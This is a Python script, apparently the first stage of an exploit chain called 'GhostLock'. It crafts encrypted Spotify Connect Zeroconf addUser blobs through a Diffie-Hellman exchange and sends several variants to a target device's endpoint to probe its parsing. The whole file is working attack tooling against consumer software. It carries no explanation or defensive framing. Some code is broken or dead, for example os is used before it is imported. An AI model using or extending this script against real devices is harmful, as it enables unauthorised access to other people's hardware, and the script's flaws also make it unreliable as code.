#!/usr/bin/env python3
"""Electra stage-1: craft well-formed Spotify Zeroconf addUser blobs (GhostLock chain prep).

Protocol per librespot reference implementation (librespot-org/librespot):
  getInfo -> device DH public key (768-bit prime, g=2)
  addUser -> params userName, clientKey (our DH pub, b64), blob (b64):
    blob = IV(16) || AES128-CTR(encryption_key, IV, plaintext) || HMAC-SHA1(checksum_key, ct)
    base_key        = SHA1(shared_dh)[:16]
    checksum_key    = HMAC-SHA1(base_key, "checksum")
    encryption_key  = HMAC-SHA1(base_key, "encryption")
  plaintext        = base64(inner_blob)
  inner_blob       = [u8 ver][len-str user][u8][varint auth_type][u8][len auth_data]
  (the device derives an AES-192 key from SHA1(device_id)+PBKDF2(username,0x100) to
   decrypt a further base64 layer inside auth_data in some flows)
"""
import base64, hashlib, hmac, json, socket, struct, sys, urllib.request, urllib.parse
from Crypto.Cipher import AES

HOST = os.environ.get('ECHO_HOST', '192.0.2.109')
PORT = 4070
BASE = f'http://{HOST}:{PORT}/spotifyConnect'

DH_PRIME = int.from_bytes(bytes([
    0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xc9,0x0f,0xda,0xa2,0x21,0x68,0xc2,0x34,
    0xc4,0xc6,0x62,0x8b,0x80,0xdc,0x1c,0xd1,0x29,0x02,0x4e,0x08,0x8a,0x67,0xcc,0x74,
    0x02,0x0b,0xbe,0xa6,0x3b,0x13,0x9b,0x22,0x51,0x4a,0x08,0x79,0x8e,0x34,0x04,0xdd,
    0xef,0x95,0x19,0xb3,0xcd,0x3a,0x43,0x1b,0x30,0x2b,0x0a,0x6d,0xf2,0x5f,0x14,0x37,
    0x4f,0xe1,0x35,0x6d,0x6d,0x51,0xc2,0x45,0xe4,0x85,0xb5,0x76,0x62,0x5e,0x7e,0xc6,
    0xf4,0x4c,0x42,0xe9,0xa6,0x3a,0x36,0x20,0xff,0xff,0xff,0xff,0xff,0xff,0xff,0xff]), 'big')
DH_G = 2

def http(method, path_qs, body=None, timeout=5, content_type=None):
    url = BASE + ('?' + path_qs.split('?',1)[1] if '?' in path_qs else '')
    # path_qs carries both path and query when present
    req = urllib.request.Request(f'http://{HOST}:{PORT}{path_qs}', method=method,
                                 data=body.encode() if body else None)
    if body is not None and content_type:
        req.add_header('Content-Type', content_type)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')
    except Exception as e:
        return None, f'(error: {e})'

def get_info():
    code, body = http('GET', '/spotifyConnect?action=getInfo')
    return json.loads(body) if code == 200 else (code, body)

def encode_len_int(n):
    # read_int: lo byte; if hi bit set, next byte <<7
    if n < 0x80: return bytes([n])
    return bytes([(n & 0x7f) | 0x80, (n >> 7) & 0xff])

def pack_len_bytes(b):
    return encode_len_int(len(b)) + b

def craft_add_user(device_id, device_pub_b64, username, auth_type, auth_data, user_ver=1):
    # our DH keys (95-byte LE private like librespot)
    import os
    priv = int.from_bytes(os.urandom(95), 'little')
    our_pub = pow(DH_G, priv, DH_PRIME)
    their_pub = int.from_bytes(base64.b64decode(device_pub_b64), 'big')
    shared = pow(their_pub, priv, DH_PRIME)
    sb_unpadded = shared.to_bytes((shared.bit_length()+7)//8 or 1, 'big')
    sb_padded = shared.to_bytes(96, 'big')  # C bignum: fixed-width zero-padded
    shared_bytes = sb_padded
    base_key = hashlib.sha1(shared_bytes).digest()[:16]
    checksum_key = hmac.new(base_key, b'checksum', hashlib.sha1).digest()
    encryption_key = hmac.new(base_key, b'encryption', hashlib.sha1).digest()

    inner = (bytes([user_ver])
             + pack_len_bytes(username.encode())
             + b'\x01'
             + encode_len_int(auth_type)
             + b'\x01'
             + pack_len_bytes(auth_data))
    plaintext = base64.b64encode(inner)

    iv = os.urandom(16)
    cipher = AES.new(encryption_key[:16], AES.MODE_CTR, nonce=b'', initial_value=iv)
    ct = cipher.encrypt(plaintext)
    mac = hmac.new(checksum_key, ct, hashlib.sha1).digest()
    blob = iv + ct + mac
    b64_std = base64.b64encode(blob).decode()
    b64_url = base64.urlsafe_b64encode(blob).decode().rstrip('=')
    b64_nopad = b64_std.rstrip('=')
    our_pub_bytes = our_pub.to_bytes(96, 'big')  # fixed-width like the device's key
    b64_blob = base64.b64encode(blob).decode()
    return {
        'userName': username,
        'blob': b64_blob,
        'clientKey': base64.b64encode(our_pub_bytes).decode(),
        'loginId': username,
        'tokenType': 'accesstoken',
        'userNameLen': len(username),
        'blobLen': len(blob),  # decoded: IV+CT+MAC length
        'tokenTypeLen': len('accesstoken'),
        '_variants': {
            'std': b64_std,
            'urlsafe': b64_url,
            'nopad': b64_nopad,
        },
        '_debug': {'shared_padded': shared_bytes.hex()[:32], 'shared_unpadded': sb_unpadded.hex()[:32],
                   'base_key': base_key.hex(), 'inner_len': len(inner), 'pub_len': len(our_pub_bytes)},
    }

def send_add_user(params):
    params = {'action': 'addUser', **{k: v for k, v in params.items() if not k.startswith('_')}}
    body = urllib.parse.urlencode(params)
    return http('POST', '/spotifyConnect', body=body, content_type='application/x-www-form-urlencoded')

if __name__ == '__main__':
    info = get_info()
    if not isinstance(info, dict):
        print('getInfo failed:', info); sys.exit(1)
    device_id = info.get('deviceID', '')
    device_pub = info.get('publicKey', '')
    if not device_id or not device_pub:
        raise SystemExit('getInfo returned no usable deviceID/publicKey - is the target a Spotify Connect device?')
    print(f"device_id={device_id}")

    username = 'fuzzuser'
    auth_type = 1
    auth_data = b'\x00' * 32
    p = craft_add_user(device_id, device_pub, username, auth_type, auth_data)
    print('debug:', p['_debug'])

    # encoding variants for the blob/clientKey params
    import urllib.parse as up
    variants = []
    for lid in (username, '', device_id):
        for tt in ('accesstoken', 'default'):
            variants.append((f'loginId={lid[:20]}&tokenType={tt}', lid, tt))
    for name, blob_v, ck_v in []:
        pass
    results = []
    login_id, token_type = username, 'accesstoken'
    param_sets = [
        ('3-lens', {'action': 'addUser', 'userName': username, 'blob': p['blob'],
                    'clientKey': p['clientKey'], 'loginId': login_id, 'tokenType': token_type,
                    'userNameLen': len(username), 'blobLen': len(p['blob']),
                    'tokenTypeLen': len(token_type)}),
        ('ordered+lens', {'action': 'addUser', 'userName': username, 'userNameLen': len(username),
                          'blob': p['blob'], 'blobLen': len(p['blob']), 'clientKey': p['clientKey'],
                          'loginId': login_id, 'tokenType': token_type, 'tokenTypeLen': len(token_type)}),
        ('no-lens-baseline', {'action': 'addUser', 'userName': username, 'blob': p['blob'],
                              'clientKey': p['clientKey'], 'loginId': login_id, 'tokenType': token_type}),
    ]
    for name, pdict in param_sets:
        body = urllib.parse.urlencode(pdict)
        req = urllib.request.Request(f'http://{HOST}:{PORT}/spotifyConnect', method='POST',
                                     data=body.encode())
        req.add_header('Content-Type', 'application/x-www-form-urlencoded')
        try:
            with urllib.request.urlopen(req, timeout=6) as r:
                results.append((name, r.status, r.read().decode('utf-8','replace')[:200]))
        except urllib.error.HTTPError as e:
            results.append((name, e.code, e.read().decode('utf-8','replace')[:200]))
        except Exception as e:
            results.append((name, None, f'error: {e}'))
    for name, code, body in results:
        print(f'[{name}] {code} {body}')
